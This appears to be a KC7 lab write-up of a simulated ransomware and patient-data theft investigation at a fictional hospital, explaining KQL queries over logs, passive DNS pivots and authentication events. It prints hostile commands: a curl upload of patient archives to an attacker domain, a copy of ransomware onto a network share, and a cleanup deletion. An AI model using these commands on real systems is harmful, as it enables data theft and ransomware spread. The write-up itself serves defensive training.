# KC7: JoJo's Hospital Ransomware Investigation

## Section 1: Ransomware and Data Exfiltration Investigation

## 1\. Executive Summary

This investigation examined a ransomware incident affecting JoJo's Hospital. The primary objectives were to determine the extent of the encryption, identify the workstation associated with the incident, investigate suspicious process execution, trace the infrastructure used by the attackers, and identify evidence of patient data theft.

I conducted the investigation using Kusto Query Language (KQL), analyzing employee records, file creation events, process execution records, network activity, passive DNS records, and authentication events.

The investigation identified 6,420 files with the `.encrypted` extension across 321 unique computers. A ransom note named `We_Have_Your_Data_Pay_Up.txt` was discovered on a workstation associated with Anthony Davis, a Senior IT Administrator.

Further investigation revealed suspicious activity involving a ransomware executable named `lockbyte_ransomer.exe`, which was copied into a hospital network share under the name `spread_ransomware.exe`.

In addition to encryption, the investigation identified evidence of patient data collection and exfiltration. An executable named `patient_data_exporter.exe` was used to collect patient records into three ZIP archives. The attackers subsequently used `curl` to transfer the archives to an external domain.

Finally, passive DNS and network event analysis identified additional domains and IP addresses associated with the suspicious infrastructure. These indicators were also used to investigate reconnaissance activity and suspicious authentication involving the account `andavis`.

---

## 2\. Investigation Environment and Data Sources

The investigation relied on the following security event tables:

| Table | Investigation purpose |
| --- | --- |
| `Employees` | Identifying employees and associating computers with their owners. |
| `FileCreationEvents` | Identifying encrypted files and locating the ransom note. |
| `ProcessEvents` | Investigating suspicious process execution and command-line activity. |
| `OutboundNetworkEvents` | Identifying external connections and the source of suspicious executables. |
| `PassiveDns` | Identifying IP addresses and other domains associated with suspicious infrastructure. |
| `InboundNetworkEvents` | Investigating requests originating from suspicious IP addresses. |
| `AuthenticationEvents` | Identifying suspicious authentication activity involving hospital accounts. |

All queries were performed using Kusto Query Language (KQL).

### Understanding the KQL operators used

Before examining the findings, it is useful to understand some of the operators used throughout the investigation:

- `take`: Returns a specified number of records from a table.
- `where`: Filters records based on a condition.
- `summarize`: Performs aggregation operations on records.
- `count()`: Counts the number of records.
- `by`: Groups records according to one or more columns.
- `distinct`: Returns unique values from a column or combination of columns.
- `endswith`: Matches strings ending with a specified value.
- `has`: Searches for a specified term in a string column.
- `in`: Checks whether a value matches any item in a specified list.
- `between`: Filters values within a specified range.
- `datetime()`: Defines a date and time value.
- `==`: Checks whether two values are equal.
- `|`: The pipe operator, which passes the output of one operation to the next operation in the query.

These operators made it possible to progressively narrow down the investigation and correlate evidence from different event sources.

---

## 3\. Initial Investigation and Scope Assessment

I began by exploring the employee database to understand the available records and the structure of the dataset.

### 3.1 Exploring employee records

**KQL Query 1**

```kql
Employees
| take 10
```

**Explanation:**

- `Employees` specifies the table containing employee information.
- `take 10` returns ten records from the table.
- The pipe operator passes the employee records into the `take` operation.

I used this query to inspect sample records and understand the types of information available, including employee identities, hostnames, email addresses, and company domains.

This was an initial reconnaissance step to understand the available data before moving into the incident investigation.

### 3.2 Grouping employees by company domain

**KQL Query 2**

```kql
Employees
| summarize count() by company_domain
```

**Explanation:**

- `summarize` performs an aggregation on the employee records.
- `count()` calculates the number of records in each group.
- `by company_domain` groups the records according to their company domain.

This query provided an overview of how employee records were distributed across company domains.

It also helped establish familiarity with the employee dataset before investigating individual machines and users.

No specific numerical result from this query was recorded in my investigation notes.

### 3.3 Identifying encrypted files

After exploring the employee records, I moved to the `FileCreationEvents` table to investigate the impact of the ransomware.

I started by searching for files with the `.encrypted` extension.

**KQL Query 3**

```kql
FileCreationEvents
| where filename endswith ".encrypted"
| count
```

**Explanation:**

- `FileCreationEvents` selects the table containing file creation activity.
- `where filename endswith ".encrypted"` filters the records to include only filenames ending in `.encrypted`.
- `count()` calculates the total number of matching records.

The `endswith` operator is useful here because it allows me to search for a specific file extension without needing to know the complete filenames.

**Finding:**

The query returned exactly **6,420 records** matching the `.encrypted` extension.

This provided evidence of widespread file encryption within the hospital environment.

### 3.4 Identifying the number of affected computers

Knowing the total number of encrypted files was not enough. I also needed to establish how many individual computers were affected.

I used the hostname field to identify unique computers associated with the encrypted files.

**KQL Query 4**

```kql
FileCreationEvents
| where filename endswith ".encrypted"
| distinct hostname
| count
```

**Explanation:**

This query contains three operations:

1. `where filename endswith ".encrypted"` filters the file creation events to include only encrypted files.
2. `distinct hostname` removes duplicate hostnames, leaving one occurrence of each unique computer.
3. `count()` counts the resulting unique hostnames.

For example, if one computer had hundreds of encrypted files, its hostname would still appear only once after applying `distinct`.

**Finding:**

The result was **321 unique computers**.

This means the dataset contained encrypted-file events associated with 321 different hostnames.

Together, the results from the previous two queries established the initial scope:

| Indicator | Finding |
| --- | --: |
| Files matching `.encrypted` | 6,420 |
| Unique affected hostnames | 321 |

The findings indicated that the ransomware incident affected multiple computers rather than being restricted to a single endpoint.

---

## 4\. Locating the Ransom Note

After establishing the scope of the encryption, I searched for a file that could provide direct evidence of the attackers' ransom demand.

Ransomware operators commonly leave ransom notes containing instructions for victims. These notes can help confirm the nature of an incident and identify a potentially important endpoint for further investigation.

I searched for the specific filename:

`We_Have_Your_Data_Pay_Up.txt`

### 4.1 Searching for the ransom note

**KQL Query 5**

```kql
FileCreationEvents
| where filename == "We_Have_Your_Data_Pay_Up.txt"
```

**Explanation:**

- `FileCreationEvents` selects file creation records.
- `where` filters the records according to a specified condition.
- `filename == "We_Have_Your_Data_Pay_Up.txt"` searches for an exact filename match.

Unlike `has`, which searches for a term within a string, the equality operator `==` checks whether the filename matches the supplied value.

**Finding:**

The investigation identified the following ransom note:

| Attribute | Value |
| --- | --- |
| Filename | `We_Have_Your_Data_Pay_Up.txt` |
| SHA256 | `97c348e95c8a8aeb8808f76434d73a92bbcb6b4586788365762b22624990b018` |
| Hostname | `AMFB-MACHINE` |
| Username | `andavis` |
| Process name | `explorer.exe` |
| Full path | `C:\Users\andavis\Documents\We_Have_Your_Data_Pay_Up.txt` |

The ransom note was found on the computer named `AMFB-MACHINE`.

The SHA256 value provides a cryptographic fingerprint of the identified file. It can be used to identify and compare the same file across other security records or threat intelligence sources.

The hostname and username were particularly important because they provided the information needed to identify the employee associated with the affected workstation.

### 4.2 Identifying the workstation owner

I used the hostname obtained from the ransom note to query the employee database.

**KQL Query 6**

```kql
Employees
| where hostname == "AMFB-MACHINE"
```

**Explanation:**

- `Employees` selects the employee information table.
- `where hostname == "AMFB-MACHINE"` filters the employee records to find the employee associated with the specified hostname.

This allowed me to correlate the endpoint identified in the file creation events with the employee database.

**Finding:**

The query identified the following employee:

| Attribute | Value |
| --- | --- |
| Name | Anthony Davis |
| Username | `andavis` |
| IP address | `10.10.0.1` |
| Email | `anthony_davis@jojoshospital.org` |
| Role | Senior IT Administrator |
| Hostname | `AMFB-MACHINE` |

The workstation containing the ransom note was therefore associated with Anthony Davis, who held the position of Senior IT Administrator.

Because this workstation contained the ransom note and was associated with an administrative employee, I selected it as the primary endpoint for further investigation.

---

## 5\. Investigating Process Activity on the Affected Workstation

After identifying the workstation, I moved to the `ProcessEvents` table.

The purpose of this step was to examine process execution activity on `AMFB-MACHINE` during the ransomware incident.

Process event data is particularly valuable during endpoint investigations because it can reveal executable names, command-line arguments, and other details about actions performed on a computer.

### 5.1 Filtering process events by hostname and date

**KQL Query 7**

```kql
ProcessEvents
| where hostname == "AMFB-MACHINE"
| where timestamp between (datetime(2024-06-17) .. datetime(2024-06-18))
```

**Explanation:**

This query applies two filters to the process event records.

First:

```kql
where hostname == "AMFB-MACHINE"
```

This limits the results to events originating from the affected workstation.

Second:

```kql
where timestamp between (datetime(2024-06-17) .. datetime(2024-06-18))
```

This filters the events to the specified date and time range.

- `timestamp` identifies the event timestamp.
- `datetime()` defines the beginning and ending date values.
- `between` selects timestamps within the specified range, including the boundary values.

The purpose was to focus the investigation on activity around June 17, 2024, rather than examining unrelated process events from other dates.

### 5.2 Examining process command lines

After running the query, I examined the `process_commandline` column.

This field was important because it contained the command-line instructions associated with process execution.

By reviewing the results, I identified suspicious activity involving an executable named:

`lockbyte_ransomer.exe`

The suspicious command was:

```cmd
cmd.exe /c copy C:\Users\andavis\Downloads\lockbyte_ransomer.exe \\jojos-hospital.org\shared\spread_ransomware.exe
```

### Understanding the command

This command can be broken down into several parts:

**1\.** `cmd.exe`

This launches the Windows Command Prompt.

**2\.** `/c`

This instructs Command Prompt to execute the command that follows and then terminate.

**3\.** `copy`

This is a Windows command used to copy files from one location to another.

**4\. Source file**

```text
C:\Users\andavis\Downloads\lockbyte_ransomer.exe
```

This is the location of the original executable in Anthony Davis's Downloads directory.

**5\. Destination file**

```text
\\jojos-hospital.org\shared\spread_ransomware.exe
```

This is the destination on a network share.

The destination uses a UNC path (Universal Naming Convention), which allows Windows systems to access shared network resources.

A UNC path generally follows this structure:

```text
\\server\share\directory\filename
```

In this case:

- `jojos-hospital.org` identifies the network host.
- `shared` identifies the network share.
- `spread_ransomware.exe` is the destination filename.

### Investigation finding

The command showed that the executable was copied from Anthony's Downloads directory into the hospital's shared network folder.

The filename also changed:

| Original filename | Destination filename |
| --- | --- |
| `lockbyte_ransomer.exe` | `spread_ransomware.exe` |

This was a significant finding because it demonstrated that a suspicious executable was placed in a shared hospital resource.

Network shares can provide access to files across multiple computers. If users or systems have permission to access the share, the executable may become available to them.

This could facilitate ransomware distribution across the environment.

However, the copy command alone does not prove that every computer accessed or executed the executable. It establishes that the file was copied to the shared location. The separate encryption events provide evidence of the broader impact.

### 5.3 Revisiting process activity

I continued examining the process activity on the same workstation to investigate whether other suspicious operations had occurred.

**KQL Query 8**

```kql
ProcessEvents
| where hostname == "AMFB-MACHINE"
| where timestamp between (datetime(2024-06-17) .. datetime(2024-06-18))
```

This is the same query used previously.

I ran it again while continuing to inspect the process records and their command-line values.

The purpose of this second examination was to look beyond ransomware distribution and identify other suspicious activities that could indicate data theft.

During this review, I discovered evidence involving an executable named:

`patient_data_exporter.exe`

This discovery shifted the investigation from ransomware deployment to potential data exfiltration.

---

## 6\. Investigating Patient Data Collection and Exfiltration

The discovery of `patient_data_exporter.exe` was particularly concerning because the hospital stored sensitive patient information.

I examined the process activity and identified commands associated with collecting records from several hospital directories.

The attackers used the executable to organize the collected information into three ZIP archives.

### 6.1 Identifying the collected patient records

The investigation identified the following archive names and source directories:

| Archive name | Source directory |
| --- | --- |
| `patient_data_1.zip` | `\\jojos-hospital-server\important_data\patient_records` |
| `patient_data_2.zip` | `\\jojos-hospital-server\important_data\archive\patient-records` |
| `patient_data_3.zip` | `\\jojos-hospital-server\important_data\old-patient-data` |

These paths indicate that the attackers accessed patient information stored in multiple locations on the hospital's network.

The three ZIP archives provided evidence of the data collection and staging process.

### 6.2 Understanding ZIP archives and data staging

A ZIP archive is a compressed file format that can contain one or more files and directories.

Attackers frequently use archives during data exfiltration because grouping files into fewer archives can make information easier to transfer.

In this investigation, the collected patient records were organized into three separate archives:

- `patient_data_1.zip`
- `patient_data_2.zip`
- `patient_data_3.zip`

This activity represents data staging: collecting information and preparing it for transfer outside the environment.

### 6.3 Uploading the collected information

After preparing the archives, the attackers used `curl` with the `-T` option to transfer files to an external domain:

`secure-health-access.com`

The destination directory was:

```text
/upload
```

#### Understanding `curl -T`

`curl` is a command-line utility used to communicate with remote servers through various network protocols.

The `-T` option specifies a local file to transfer to a remote destination.

Its general syntax is:

```text
curl -T <local-file> <destination-URL>
```

For example, the following is an illustration of the upload syntax, not a recovered command line from the investigation:

```text
curl -T patient_data_1.zip https://secure-health-access.com/upload/
```

In this incident, the attackers used this transfer mechanism to move the collected archives to the external upload directory.

The use of the same external domain later identified during the investigation provided an important connection between the data collection activity and the attacker's infrastructure.

### 6.4 Attempting to remove the staged archives

After transferring the files, the attackers attempted to delete the locally stored ZIP archives.

The command observed in the investigation was:

```cmd
del C:\Users\andavis\Documents\patient_data_*.zip
```

#### Understanding the command

**1\.** `del`

This is a Windows command used to delete files.

**2\.** `C:\Users\andavis\Documents\`

This specifies the directory containing the files.

**3\.** `patient_data_*.zip`

This is a wildcard filename pattern.

The `*` wildcard matches any sequence of characters.

Consequently, the pattern matches filenames that begin with `patient_data_` and end with `.zip`.

For example:

- `patient_data_1.zip`
- `patient_data_2.zip`
- `patient_data_3.zip`

The command therefore attempts to delete matching ZIP archives from Anthony Davis's Documents directory.

### Investigation finding

This activity suggests that the attackers attempted to remove the locally staged patient data archives after transferring them.

It is important to distinguish this action from complete anti-forensic activity: deleting these ZIP files does not establish that system logs, original patient records, or all other evidence were removed.

Nevertheless, it demonstrates an attempt to clean up the local files used during the data collection process.

---

## 7\. Identifying the Source of the Data Exporter

After identifying `patient_data_exporter.exe`, I wanted to determine where the suspicious executable originated.

I moved to the `OutboundNetworkEvents` table to search for network activity associated with the executable's filename.

### 7.1 Searching outbound network events

**KQL Query 9**

```kql
OutboundNetworkEvents
| where url has "patient_data_exporter.exe"
```

**Explanation:**

- `OutboundNetworkEvents` selects records associated with outbound network connections.
- `where` filters the results.
- `url` specifies the URL field being investigated.
- `has "patient_data_exporter.exe"` searches the URL for the specified term.

The `has` operator is useful when the full URL is unknown but a recognizable filename or term is available.

**Finding:**

The investigation identified the following outbound connection:

| Attribute | Value |
| --- | --- |
| Source IP | `10.10.0.1` |
| Full URL | `https://secure-health-access.com/tools/patient_data_exporter.exe` |
| Domain | `secure-health-access.com` |
| Timestamp | `2024-06-17 14:22:29 UTC` |

This showed that the executable was obtained from:

```text
https://secure-health-access.com/tools/patient_data_exporter.exe
```

The source IP, `10.10.0.1`, matched the IP address associated with Anthony Davis in the employee database.

### Investigation significance

This finding established an important relationship between the suspicious executable and the external domain.

The same domain was associated with:

1. Downloading `patient_data_exporter.exe`.
2. Uploading the collected patient data archives.

This connection suggested that the domain played a central role in the data collection and exfiltration activity.

It also provided an indicator that could be used to investigate additional infrastructure associated with the suspicious domain.

---

## 8\. Threat Infrastructure Investigation Using Passive DNS

After identifying `secure-health-access.com`, I investigated its associated IP addresses.

For this, I used the `PassiveDns` table.

Passive DNS records provide information about domain-to-IP associations observed through DNS activity. These records can help investigators identify infrastructure connected to a suspicious domain and discover other domains associated with the same IP addresses.

### 8.1 Identifying IP addresses associated with the domain

**KQL Query 10**

```kql
PassiveDns
| where domain == "secure-health-access.com"
| distinct ip
```

**Explanation:**

This query performs three operations:

1. `PassiveDns` selects passive DNS records.
2. `where domain == "secure-health-access.com"` filters the results to the domain identified during the data theft investigation.
3. `distinct ip` returns unique IP addresses associated with that domain.

Using `distinct` prevents duplicate IP addresses from appearing multiple times in the results.

**Finding:**

The query returned two IP addresses:

- `203.0.113.1`
- `203.0.113.2`

These addresses became additional indicators for the investigation.

### 8.2 Pivoting on the identified IP addresses

After identifying the two IP addresses, I used them to search for other domains associated with the same infrastructure.

This investigation technique is known as pivoting.

Pivoting allows an analyst to use one known indicator to discover additional related indicators.

**KQL Query 11**

```kql
PassiveDns
| where ip in ("203.0.113.1", "203.0.113.2")
```

**Explanation:**

- `PassiveDns` selects passive DNS records.
- `where ip in (...)` filters the records to include only those associated with either of the two identified IP addresses.
- `in` checks whether the IP field matches any address in the supplied list.

Unlike the previous query, which searched for IP addresses associated with a known domain, this query works in the opposite direction.

It searches for domains associated with the IP addresses.

**Finding:**

The investigation identified another domain associated with both IP addresses:

`emr-help.net`

The infrastructure indicators identified at this stage were:

| Indicator type | Value |
| --- | --- |
| Domain | `secure-health-access.com` |
| Domain | `emr-help.net` |
| IP address | `203.0.113.1` |
| IP address | `203.0.113.2` |

This expanded the list of suspicious infrastructure associated with the incident.

The two IP addresses were subsequently used to investigate potential reconnaissance and authentication activity involving the hospital.

---

## 9\. Investigating Attacker Reconnaissance

After identifying the associated IP addresses, I investigated whether they had previously interacted with JoJo's Hospital's website.

The objective was to determine whether the suspicious infrastructure had generated requests that could indicate reconnaissance or attempts to identify weaknesses in the hospital's web environment.

I used the `InboundNetworkEvents` table for this investigation.

### 9.1 Counting requests from the suspicious IP addresses

First, I searched for all incoming web requests originating from the two identified IP addresses.

**KQL Query 12**

```kql
InboundNetworkEvents
| where src_ip in ("203.0.113.1", "203.0.113.2")
| count
```

**Explanation:**

- `InboundNetworkEvents` selects incoming network event records.
- `where src_ip in (...)` filters the records to include connections originating from either identified IP address.
- `count()` calculates the total number of matching events.

The `src_ip` field represents the source IP address associated with each request.

**Finding:**

The query returned **37 requests** originating from the two IP addresses.

This indicated that the suspicious infrastructure had interacted with the hospital's website multiple times.

However, a request count alone does not establish malicious intent. I therefore examined the URLs to identify the nature of the requests.

### 9.2 Searching for security bypass activity

I wanted to determine whether the incoming requests contained searches related to bypassing the hospital's security.

I filtered the requests using the keyword `bypass`.

**KQL Query 13**

```kql
InboundNetworkEvents
| where src_ip in ("203.0.113.1", "203.0.113.2")
| where url has "bypass"
```

**Explanation:**

The query applies two filters:

First:

```kql
where src_ip in ("203.0.113.1", "203.0.113.2")
```

This limits the search to requests from the previously identified IP addresses.

Second:

```kql
where url has "bypass"
```

This searches the URL field for the term `bypass`.

Combining these conditions allows the investigation to focus specifically on security-related requests originating from the suspicious infrastructure.

**Finding:**

The results revealed the following URL:

```text
https://jojoshospital.org/search=how+to+bypass+security+JoJo%27s+Hospital
```

The URL contained a search request related to bypassing security at JoJo's Hospital.

This was significant because it suggested that the source infrastructure had been used to investigate the hospital's security mechanisms.

The activity provided additional evidence of potential reconnaissance.

### 9.3 Searching for patient-related reconnaissance

Since the investigation had already identified patient data theft, I wanted to determine whether the same IP addresses had also searched for patient-related information.

I used the `patient` keyword to identify relevant incoming requests.

**KQL Query 14**

```kql
InboundNetworkEvents
| where src_ip in ("203.0.113.1", "203.0.113.2")
| where url has "patient"
```

**Explanation:**

This query follows the same filtering process as the previous search.

- The first `where` statement restricts the results to the two suspicious IP addresses.
- The second `where` statement searches the URL field for the term `patient`.

This makes it possible to identify requests from the suspicious infrastructure that contain patient-related search terms.

**Finding:**

The query identified two searches related to patient information and records.

This discovery was important because the investigation had already identified the use of `patient_data_exporter.exe` to collect patient records.

The relationship between the reconnaissance activity and the later data collection suggests that patient information was an important target during the incident.

---

## 10\. Investigating Suspicious Authentication Activity

After examining the network reconnaissance activity, I wanted to determine whether the suspicious IP addresses had also been involved in authentication attempts against hospital accounts.

A compromised account can provide attackers with access to internal systems and information. Therefore, identifying authentication events associated with suspicious infrastructure was an important step in the investigation.

I used the `AuthenticationEvents` table.

### 10.1 Searching authentication events from the suspicious IP addresses

**KQL Query 15**

```kql
AuthenticationEvents
| where src_ip in ("203.0.113.1", "203.0.113.2")
```

**Explanation:**

- `AuthenticationEvents` selects authentication-related event records.
- `where src_ip in (...)` filters the records to include authentication activity originating from either suspicious IP address.

This query allowed me to examine authentication attempts associated with the infrastructure identified through the passive DNS investigation.

**Finding:**

The results identified a successful authentication event with the following details:

| Attribute | Value |
| --- | --- |
| Source IP | `203.0.113.1` |
| Username | `andavis` |
| Hostname | `MAIL-SERVER01` |
| Description | A user attempted to log in to their email |
| Timestamp | `2024-05-20 00:00:00 UTC` |
| Authentication result | Successful |

The username associated with the authentication event was `andavis`, which was also associated with Anthony Davis's workstation containing the ransom note.

This established a connection between the suspicious source IP and an account associated with the affected workstation.

### 10.2 Correlating the authentication evidence

The authentication event was recorded on May 20, 2024.

The ransomware-related process activity investigated on `AMFB-MACHINE` occurred on June 17, 2024.

This means that the authentication event occurred approximately four weeks before the observed ransomware activity.

The difference in timestamps is important when reconstructing the incident timeline.

The May 20 event may represent an earlier access indicator, but the evidence collected in this section does not independently establish that this authentication event was the initial compromise.

Further investigation would be necessary to determine how the account was accessed, whether the authentication was legitimate, and whether the activity was directly connected to the June ransomware incident.

---

## 11\. Consolidated Indicators and Evidence

The investigation identified several indicators associated with the incident.

### 11.1 Endpoint and user information

| Indicator | Value |
| --- | --- |
| Affected hostname | `AMFB-MACHINE` |
| Associated user | `andavis` |
| Employee | Anthony Davis |
| Job role | Senior IT Administrator |
| Internal IP | `10.10.0.1` |
| Employee email | `anthony_davis@jojoshospital.org` |

### 11.2 Ransomware indicators

| Indicator | Value |
| --- | --- |
| Ransom note | `We_Have_Your_Data_Pay_Up.txt` |
| Ransom note SHA256 | `97c348e95c8a8aeb8808f76434d73a92bbcb6b4586788365762b22624990b018` |
| Original executable | `lockbyte_ransomer.exe` |
| Shared-folder executable | `spread_ransomware.exe` |
| Encrypted file records | 6,420 |
| Unique affected hostnames | 321 |

### 11.3 Data theft indicators

| Indicator | Value |
| --- | --- |
| Data collection executable | `patient_data_exporter.exe` |
| First archive | `patient_data_1.zip` |
| Second archive | `patient_data_2.zip` |
| Third archive | `patient_data_3.zip` |
| Exfiltration domain | `secure-health-access.com` |
| Upload directory | `/upload` |
| Executable download URL | `https://secure-health-access.com/tools/patient_data_exporter.exe` |
| Download timestamp | `2024-06-17 14:22:29 UTC` |

### 11.4 Network infrastructure indicators

| Indicator type | Value |
| --- | --- |
| Domain | `secure-health-access.com` |
| Associated domain | `emr-help.net` |
| IP address | `203.0.113.1` |
| IP address | `203.0.113.2` |

### 11.5 Reconnaissance and authentication findings

| Activity | Finding |
| --- | --- |
| Incoming web requests | 37 |
| Security-related search | Request containing `bypass` |
| Patient-related searches | 2 |
| Suspicious authentication source | `203.0.113.1` |
| Associated username | `andavis` |
| Authentication hostname | `MAIL-SERVER01` |
| Authentication date | May 20, 2024 |
| Authentication result | Successful |

---

## 12\. Investigation Timeline

The following timeline summarizes the dated events identified during the investigation.

| Date and time (UTC) | Event |
| --- | --- |
| May 20, 2024, 00:00 | Successful authentication associated with `andavis` from `203.0.113.1`. |
| June 17, 2024, 14:22:29 | Outbound network event associated with the download URL for `patient_data_exporter.exe`. |
| June 17-18, 2024 | Process activity investigated on `AMFB-MACHINE`. |

The exact timestamps for the ransomware file deployment, patient record collection, ZIP uploads, and deletion command were not included in the investigation notes. Therefore, they have not been assigned invented timestamps in this timeline.

---

## 13\. Final Assessment and Conclusion

The investigation identified evidence of a ransomware incident affecting multiple computers within JoJo's Hospital. It also revealed suspicious activity involving the collection and transfer of sensitive patient information.

The major findings were:

**1\. Widespread file encryption**

A total of 6,420 files matching the `.encrypted` extension were identified across 321 unique computer hostnames. This established the scale of the incident within the available dataset.

**2\. Identification of an affected workstation**

The ransom note `We_Have_Your_Data_Pay_Up.txt` was discovered on `AMFB-MACHINE`, a workstation associated with Anthony Davis, a Senior IT Administrator.

**3\. Ransomware distribution activity**

The investigation identified a command copying `lockbyte_ransomer.exe` from the user's Downloads directory into a hospital network share under the name `spread_ransomware.exe`.

This demonstrated that a suspicious executable was placed in shared network storage, potentially facilitating distribution across the hospital environment.

**4\. Patient data collection**

The attackers used `patient_data_exporter.exe` to collect patient records from three different hospital storage directories and organize them into ZIP archives.

**5\. Data exfiltration**

The collected archives were transferred using `curl -T` to the external domain `secure-health-access.com`, under the `/upload` directory.

The same domain was also associated with the executable download, connecting the data collection tool to the external transfer infrastructure.

**6\. Threat infrastructure discovery**

Passive DNS analysis identified two IP addresses associated with `secure-health-access.com`. Pivoting on these addresses revealed another associated domain, `emr-help.net`.

**7\. Reconnaissance activity**

The identified IP addresses generated 37 requests to the hospital's website. The requests included searches related to bypassing hospital security and accessing patient information.

**8\. Suspicious authentication activity**

A successful authentication event originating from one of the suspicious IP addresses was associated with the username `andavis` on `MAIL-SERVER01`. The event occurred approximately four weeks before the observed ransomware activity, making it an important lead for further investigation.

### Overall Incident Assessment

Based on the available evidence, JoJo's Hospital experienced a ransomware incident accompanied by patient data collection and external data transfer activity.

The investigation identified an affected workstation associated with a Senior IT Administrator, suspicious executable deployment through shared network storage, and activity involving the collection of sensitive patient records.

The combination of file encryption and data exfiltration is particularly significant because it indicates that the incident involved more than the disruption of hospital systems. The potential exposure of sensitive patient information also raises serious confidentiality concerns.

The evidence collected in this section provides a foundation for further incident investigation, particularly concerning the initial account compromise, the relationship between the May authentication event and the June incident, and the full scope of the attackers' access.

---

## 14\. Investigation Notes and Technical Considerations

A few technical distinctions are important when interpreting the findings:

- The 6,420 result represents matching file event records, while the 321 result represents unique hostnames with matching records. It does not establish that every file on those computers was encrypted.
- The shared-folder copy command confirms that the executable was copied to a network share. It does not independently establish execution on all 321 computers.
- The `curl -T` activity indicates file transfer activity. Confirming successful receipt would require additional server-side or transfer-result evidence.
- The deletion command targeted locally staged ZIP archives. It does not establish that all forensic evidence was destroyed.
- The May 20 authentication event predates the June 17 ransomware activity. Its relationship to the incident remains a lead rather than a confirmed initial-access event.
- The addresses `203.0.113.1` and `203.0.113.2` fall within the documentation-only TEST-NET-3 address range. They should be treated as lab or sanitized indicators, not as real-world attacker infrastructure for attribution purposes.

These distinctions ensure that the investigation remains evidence-based and that conclusions are not overstated.

**End of Section 1.**
